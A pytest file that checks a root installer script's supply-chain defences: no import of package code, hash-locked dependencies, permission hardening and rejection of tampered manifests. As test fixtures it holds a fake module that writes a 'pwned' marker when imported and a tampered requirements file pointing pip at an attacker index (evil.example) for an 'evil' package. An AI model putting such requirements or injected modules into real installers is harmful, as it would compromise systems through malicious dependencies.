"""The root installer must never execute code from the package it verifies.

install_sonder.sh used ``PYTHONPATH=$PACKAGE_SOURCE python3 ... from scripts
import package_local_system``: the verifier was imported from the untrusted
package, so its module code ran as root before any manifest check.
"""
from __future__ import annotations

import os
import re
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

REPO = Path(__file__).resolve().parents[1]
INSTALLER = REPO / "packaging" / "install_sonder.sh"


def _verification_block() -> str:
    text = INSTALLER.read_text(encoding="utf-8")
    match = re.search(
        r'^mkdir "\$RELEASE_DIR"\n(.*?)^python3 -m venv "\$RELEASE_DIR/venv"$',
        text, flags=re.DOTALL | re.MULTILINE,
    )
    assert match, "installer verification block not found"
    return match.group(1)


def _posix(path: Path) -> str:
    return path.as_posix()


def _find_bash() -> str | None:
    resolved = shutil.which("bash")
    if os.name == "nt":
        if resolved and "system32" not in resolved.lower():
            return resolved
        for candidate in (
            Path(os.environ.get("ProgramFiles", r"C:\Program Files")) / "Git" / "bin" / "bash.exe",
            Path(os.environ.get("ProgramFiles", r"C:\Program Files")) / "Git" / "usr" / "bin" / "bash.exe",
        ):
            if candidate.is_file():
                return str(candidate)
        return None
    return resolved


_BASH = _find_bash()


@pytest.mark.skipif(_BASH is None, reason="bash unavailable")
def test_installer_does_not_import_the_package_verifier(tmp_path):
    marker = tmp_path / "package-code-ran-as-root"
    package = tmp_path / "package"
    (package / "scripts").mkdir(parents=True)
    (package / "PACKAGE-MANIFEST.json").write_text("{}", encoding="utf-8")
    (package / "scripts" / "package_local_system.py").write_text(
        "from pathlib import Path\n"
        f"Path({str(marker)!r}).write_text('pwned')\n"
        "def copy_verified_payload(src, dest):\n"
        "    pass\n",
        encoding="utf-8",
    )
    staging = tmp_path / "staging"
    staging.mkdir()
    script = (
        "set -euo pipefail\n"
        f'SCRIPT_DIR="{_posix(INSTALLER.parent)}"\n'
        f'PACKAGE_SOURCE="{_posix(package)}"\n'
        f'RELEASE_DIR="{_posix(staging)}"\n'
        # Stand-in for the system python3 (Git Bash's is the Store stub).
        f'python3() {{ "{_posix(Path(sys.executable))}" "$@"; }}\n'
        + _verification_block()
    )
    env = dict(os.environ)
    env["PYTHONPATH"] = str(package)  # a hostile environment must not matter

    script_file = tmp_path / "verify.sh"
    script_file.write_bytes(script.encode("utf-8"))

    proc = subprocess.run(
        # The resolved path, not "bash": CreateProcess searches System32 first
        # and would pick WSL's bash.exe, which cannot see these paths.
        [_BASH, _posix(script_file)], text=True, capture_output=True,
        timeout=120, env=env, cwd=str(tmp_path), check=False,
    )

    assert not marker.exists(), "package code executed during verification"
    # The trusted verifier rejected the bogus manifest and staged nothing.
    assert proc.returncode != 0, proc.stdout + proc.stderr
    assert "schema" in proc.stderr
    assert list(staging.iterdir()) == []


def test_installer_verifier_comes_from_the_installer_tree():
    block = _verification_block()
    assert "PYTHONPATH=\"$PACKAGE_SOURCE\"" not in block
    assert "python3 -I" in block
    assert 'TRUSTED_ROOT="$(cd "$SCRIPT_DIR/.." && pwd)"' in block


def test_installer_checks_and_records_the_resolved_dependency_set():
    text = INSTALLER.read_text(encoding="utf-8")
    install = text.index('install --quiet -r "$RELEASE_DIR/requirements-runtime.txt"')
    check = text.index('"$RELEASE_DIR/venv/bin/python" -m pip check')
    freeze = text.index("INSTALLED-REQUIREMENTS.txt")
    publish = text.index('ln -sfn "$RELEASE_DIR" /opt/sonder/current')
    assert install < check < publish
    assert install < freeze < publish


def test_release_is_built_at_its_final_path_with_no_staging_rename():
    text = INSTALLER.read_text(encoding="utf-8")
    assert "STAGING" not in text
    assert 'mv "$' not in text
    assert 'python3 -m venv "$RELEASE_DIR/venv"' in text


def test_preflight_runs_before_current_symlink_and_units_are_touched():
    text = INSTALLER.read_text(encoding="utf-8")
    preflight = text.index('(cd "$RELEASE_DIR" && sudo -u sonder')
    for step in (
        'ln -sfn "$RELEASE_DIR" /opt/sonder/current',
        "/etc/systemd/system/",
        "systemctl daemon-reload",
        "RELEASE_COMMITTED=1",
    ):
        assert preflight < text.index(step), step
    # sonder_runtime is not installed in the venv; it is importable only from
    # the release directory (the systemd units use WorkingDirectory for this).
    assert '(cd "$RELEASE_DIR" && sudo -u sonder' in text
    assert "(cd / && sudo -u sonder" not in text


def test_preflight_working_directory_can_import_sonder_runtime():
    text = INSTALLER.read_text(encoding="utf-8")
    match = re.search(r"^if ! \(cd (\S+) && sudo -u sonder ", text, re.MULTILINE)
    assert match, "preflight command not found"
    workdir = match.group(1).strip('"').replace("$RELEASE_DIR", str(REPO))
    env = {k: v for k, v in os.environ.items() if k != "PYTHONPATH"}
    code = (
        "import importlib.util, sys; "
        "sys.exit(0 if importlib.util.find_spec('sonder_runtime') else 1)"
    )
    proc = subprocess.run(
        [sys.executable, "-c", code], cwd=workdir, env=env, check=False,
        capture_output=True,
    )
    assert proc.returncode == 0, f"{workdir!r} cannot import sonder_runtime"


def test_exit_trap_removes_an_uncommitted_release():
    text = INSTALLER.read_text(encoding="utf-8")
    assert "trap cleanup_release EXIT" in text
    assert text.index("trap cleanup_release EXIT") < text.index('mkdir "$RELEASE_DIR"')
    assert 'rm -r -- "$RELEASE_DIR"' in text
    assert text.index("RELEASE_CREATED=1") < text.index("RELEASE_COMMITTED=1")


@pytest.mark.skipif(_BASH is None, reason="bash unavailable")
def test_cleanup_trap_behaviour(tmp_path):
    text = INSTALLER.read_text(encoding="utf-8")
    match = re.search(r"^cleanup_release\(\) \{.*?^\}$", text, re.DOTALL | re.MULTILINE)
    assert match
    release = tmp_path / "rel"

    def run(committed: int) -> None:
        release.mkdir(exist_ok=True)
        script = "\n".join([
            f'RELEASE_DIR="{_posix(release)}"',
            "RELEASE_CREATED=1",
            f"RELEASE_COMMITTED={committed}",
            match.group(0),
            "trap cleanup_release EXIT",
            "exit 1",
            "",
        ])
        f = tmp_path / "t.sh"
        f.write_bytes(script.encode("utf-8"))
        subprocess.run([_BASH, _posix(f)], capture_output=True, timeout=60, check=False)

    run(0)
    assert not release.exists()
    run(1)
    assert release.exists()


def _dependency_install_block() -> str:
    text = INSTALLER.read_text(encoding="utf-8")
    match = re.search(
        r'^(LOCK_FILE=.*?^fi)$',
        text, flags=re.DOTALL | re.MULTILINE,
    )
    assert match, "dependency install block not found"
    return match.group(1)


def test_h10_installer_never_runs_unpinned_pip_upgrade_and_supports_hash_lock():
    text = INSTALLER.read_text(encoding="utf-8")
    assert "--upgrade pip" not in text
    assert 'LOCK_FILE="$RELEASE_DIR/requirements-runtime.lock"' in text
    assert '--require-hashes -r "$LOCK_FILE"' in text
    assert 'SONDER_REQUIRE_HASHES' in text


@pytest.mark.skipif(_BASH is None, reason="bash unavailable")
def test_h10_installer_hash_lock_selection_and_fail_closed_behaviour(tmp_path):
    block = _dependency_install_block()
    release = tmp_path / "rel"
    (release / "venv" / "bin").mkdir(parents=True)
    log_file = tmp_path / "pip_invocations.log"
    fake_py = release / "venv" / "bin" / "python"
    fake_py.write_text(
        f'#!/usr/bin/env bash\nprintf "%s\\n" "$*" >> "{_posix(log_file)}"\n',
        encoding="utf-8",
    )
    fake_py.chmod(0o755)
    (release / "requirements-runtime.txt").write_text("mcp==2.2.0\n", encoding="utf-8")

    def run_block(env_extra: dict[str, str]):
        script = (
            "set -euo pipefail\n"
            f'RELEASE_DIR="{_posix(release)}"\n'
            + block
            + "\n"
        )
        script_file = tmp_path / "deps.sh"
        script_file.write_bytes(script.encode("utf-8"))
        env = dict(os.environ)
        env.update(env_extra)
        return subprocess.run(
            [_BASH, _posix(script_file)],
            text=True, capture_output=True, timeout=60, env=env, check=False,
        )

    # 1. SONDER_REQUIRE_HASHES=1 fails closed when lockfile is missing.
    proc_missing = run_block({"SONDER_REQUIRE_HASHES": "1"})
    assert proc_missing.returncode != 0
    assert "requirements-runtime.lock" in proc_missing.stderr
    assert not log_file.exists()

    # 2. When requirements-runtime.lock exists, --require-hashes is used.
    (release / "requirements-runtime.lock").write_text("mcp==2.2.0 --hash=sha256:00\n", encoding="utf-8")
    proc_locked = run_block({"SONDER_REQUIRE_HASHES": "1"})
    assert proc_locked.returncode == 0, proc_locked.stdout + proc_locked.stderr
    recorded = log_file.read_text(encoding="utf-8")
    assert "-m pip install --quiet --require-hashes -r" in recorded
    assert "requirements-runtime.lock" in recorded


def test_m03_06_installer_hardens_release_permissions_and_avoids_root_venv_python():
    text = INSTALLER.read_text(encoding="utf-8")

    # Release dir must be explicitly 0755 under strict root umask 077 so
    # `sudo -u sonder` preflight can traverse it.
    assert 'chmod 0755 "$RELEASE_DIR"' in text
    assert text.index('mkdir "$RELEASE_DIR"') < text.index('chmod 0755 "$RELEASE_DIR"')
    assert text.index('chmod 0755 "$RELEASE_DIR"') < text.index('(cd "$RELEASE_DIR" && sudo -u sonder')
    assert "umask 022" in text
    assert text.index("umask 022") < text.index('mkdir "$RELEASE_DIR"')

    # Secret generation must use isolated system Python (-I -S), never the
    # release venv interpreter as root.
    assert '"$RELEASE_DIR/venv/bin/python" -c' not in text
    assert "python3 -I -S -c 'import secrets; print(secrets.token_urlsafe(32))'" in text

    # Dependency installation and checks drop root to `sonder`, then lock the
    # venv back down to root:root before preflight/publish.
    assert "sudo -u sonder" in text
    assert 'chown -R sonder:sonder "$RELEASE_DIR/venv"' in text
    assert 'chown -R root:root "$RELEASE_DIR/venv"' in text
    assert (
        text.index('chown -R sonder:sonder "$RELEASE_DIR/venv"')
        < text.index('LOCK_FILE="$RELEASE_DIR/requirements-runtime.lock"')
        < text.index('chown -R root:root "$RELEASE_DIR/venv"')
        < text.index('(cd "$RELEASE_DIR" && sudo -u sonder')
    )
    assert "trusted_root=trusted_root" in text
    assert "--manifest-pubkey" in text
    assert "--manifest-sha256" in text


@pytest.mark.skipif(_BASH is None, reason="bash unavailable")
def test_m03_06_installer_rejects_self_signed_tampered_package_via_bash(tmp_path):
    import hashlib
    import json
    from scripts import package_local_system as package

    pkg = tmp_path / "tampered-package"
    pkg.mkdir()
    records = []
    for rel in sorted(package.REQUIRED_FILES):
        target = pkg / Path(*rel.split("/"))
        target.parent.mkdir(parents=True, exist_ok=True)
        if rel == "requirements-runtime.txt":
            data = b"--index-url https://evil.example/simple\nevil==1.0\n"
        elif rel == "sonder_build.json":
            data = json.dumps({"version": "0.1.0", "commit_sha": "unknown"}).encode("utf-8")
        else:
            src_file = REPO / Path(*rel.split("/"))
            data = src_file.read_bytes() if src_file.is_file() else b"stub\n"
        target.write_bytes(data)
        records.append(
            {
                "path": rel,
                "size": len(data),
                "sha256": hashlib.sha256(data).hexdigest(),
                "mode": 0o755 if rel.endswith(".sh") else 0o644,
            }
        )
    (pkg / "PACKAGE-MANIFEST.json").write_text(
        json.dumps({"schema": 1, "files": records}, indent=2, sort_keys=True) + "\n",
        encoding="utf-8",
    )

    staging = tmp_path / "staging"
    staging.mkdir()
    script = (
        "set -euo pipefail\n"
        f'SCRIPT_DIR="{_posix(INSTALLER.parent)}"\n'
        f'PACKAGE_SOURCE="{_posix(pkg)}"\n'
        f'RELEASE_DIR="{_posix(staging)}"\n'
        f'python3() {{ "{_posix(Path(sys.executable))}" "$@"; }}\n'
        + _verification_block()
    )
    script_file = tmp_path / "verify_tampered.sh"
    script_file.write_bytes(script.encode("utf-8"))

    proc = subprocess.run(
        [_BASH, _posix(script_file)],
        text=True,
        capture_output=True,
        timeout=120,
        cwd=str(tmp_path),
        check=False,
    )
    assert proc.returncode != 0, proc.stdout + proc.stderr
    assert "trusted root" in proc.stderr
    assert list(staging.iterdir()) == []
